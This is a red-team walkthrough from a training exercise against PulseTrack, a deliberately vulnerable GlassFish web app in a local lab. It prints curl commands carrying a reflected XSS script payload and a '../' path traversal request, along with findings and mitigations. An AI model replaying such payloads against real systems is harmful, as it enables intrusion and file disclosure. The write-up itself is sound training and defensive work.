# PulseTrack / GlassFish 4.1.1 — Red Team Walkthrough

**Exercise:** EX CHAKRAVYUH 2026  
**Date:** 24 November 2026 (IST)  
**Environment:** Ubuntu 26.04.1 on WSL (host `YASH`), Java 8, GlassFish 4.1.1, PulseTrack  
**Target:** `http://localhost:8080/pulsetrack/`  
**Evidence source:** Genuine screenshots supplied by the participant.  
**Scope:** Controlled local lab only.

## Executive Summary

Both intended application flaws were demonstrated. The search form reflected untrusted input as executable JavaScript, confirmed by a browser alert. The report viewer accepted a parent-directory path and returned a purpose-created harmless test file. No credential theft, data exfiltration, persistence, or remote-system access was performed.

## 1. Deployment and baseline

The participant ran `sudo bash mainappsetup.sh` and `sudo bash webappscript.sh`. The terminal showed GlassFish 4.1.1 active and the PulseTrack deployment marker. The dashboard, search page, and report page each returned HTTP 200.

```bash
BASE='http://localhost:8080/pulsetrack'
curl -s -o /dev/null -w 'Dashboard HTTP: %{http_code}\n' "$BASE/"
curl -s -o /dev/null -w 'Search HTTP: %{http_code}\n' "$BASE/search.jsp"
curl -s -o /dev/null -w 'Reports HTTP: %{http_code}\n' "$BASE/report.jsp"
```

**Observed result:** `200` for all three pages. See `screenshots/01_glassfish_service_installed.png` through `03_pulsetrack_dashboard.png`.

### Visual evidence of the portal

- `screenshots/03_pulsetrack_dashboard.png`: full PulseTrack dashboard showing the inventory interface.
- `screenshots/09_pulsetrack_device_reports_page.png`: Device Reports page with report-filename field and scheduled reports list.
- `screenshots/10_pulsetrack_dashboard_detail.png`: additional dashboard view and recent activity section.

These interface screenshots document the live application and are separate from the exploit-validation screenshots below.

## 2. Test A — Reflected XSS (CWE-79)

**Affected endpoint:** `GET /pulsetrack/search.jsp`  
**Parameter:** `q`

The JSP source inserts `request.getParameter("q")` in an HTML attribute and reflects the query in a results header without HTML encoding.

```bash
mkdir -p ~/glassfish-evidence/{red,blue}
curl -sG \
  --data-urlencode "q=<script>alert('PT_XSS_OK')</script>" \
  "$BASE/search.jsp" \
  -o ~/glassfish-evidence/red/01-xss-response.html

grep -n 'PT_XSS_OK' ~/glassfish-evidence/red/01-xss-response.html
```

**Observed result:** The marker appeared in the HTML response (including the input and results header). Repeating the test in Chrome showed a JavaScript popup reading `PT_XSS_OK`.

**Evidence:** `screenshots/04_xss_http_reflection.png` and `screenshots/05_xss_browser_alert.png`. The pop-up proves browser-side execution, not server-side command execution.

## 3. Test B — Path Traversal (CWE-22)

**Affected endpoint:** `GET /pulsetrack/report.jsp`  
**Parameter:** `reportFile`

The report viewer builds a filename by concatenating a reports directory and the request parameter, without enforcing a canonical path under the intended reports directory.

Create a harmless file outside the reports subdirectory:

```bash
printf 'GLASSFISH_TRAVERSAL_PROOF_2026\n' | \
  sudo tee /opt/glassfish4/glassfish/domains/domain1/config/pt_proof.txt
```

Request that marker through `../` traversal:

```bash
curl -sG \
  --data-urlencode 'reportFile=../pt_proof.txt' \
  "$BASE/report.jsp" \
  -o ~/glassfish-evidence/red/02-traversal-response.html

grep -n 'GLASSFISH_TRAVERSAL_PROOF_2026' \
  ~/glassfish-evidence/red/02-traversal-response.html
```

**Observed result:** The HTTP response included `GLASSFISH_TRAVERSAL_PROOF_2026` in the report-output area, at line 46 of the captured response. This confirms a traversal read of a deliberately created file, not arbitrary production-file disclosure.

**Evidence:** `screenshots/06_traversal_marker_creation.png` and `screenshots/07_traversal_marker_read.png`.

## 4. Findings

| Finding | Verified | Impact demonstrated |
|---|---|---|
| Reflected XSS / CWE-79 | Yes | JavaScript execution in test browser |
| Path Traversal / CWE-22 | Yes | Read of harmless marker file outside reports directory |
| Account takeover | No | Not tested or observed |
| Server-side code execution | No | Not tested or observed |
| Lateral movement / exfiltration | No | Not observed |

## 5. Mitigations

1. Apply context-sensitive output escaping to JSP values rendered in HTML attributes or HTML text.
2. Validate `reportFile` against an allowed list, enforce canonical directory containment and limit the GlassFish service account's file permissions.
3. Enable request-level HTTP logging with timestamps and source addresses; separately correlate this activity with Blue Team monitoring.
4. Keep this intentionally vulnerable training application bound to an authorized local lab.

## 6. Evidence integrity and handoff

These are genuine participant screenshots copied without edits. Original screenshots and SHA-256 hashes are listed in `screenshots/manifest.sha256`. The screenshots do not provide exact per-request server timestamps or proof of production exposure.
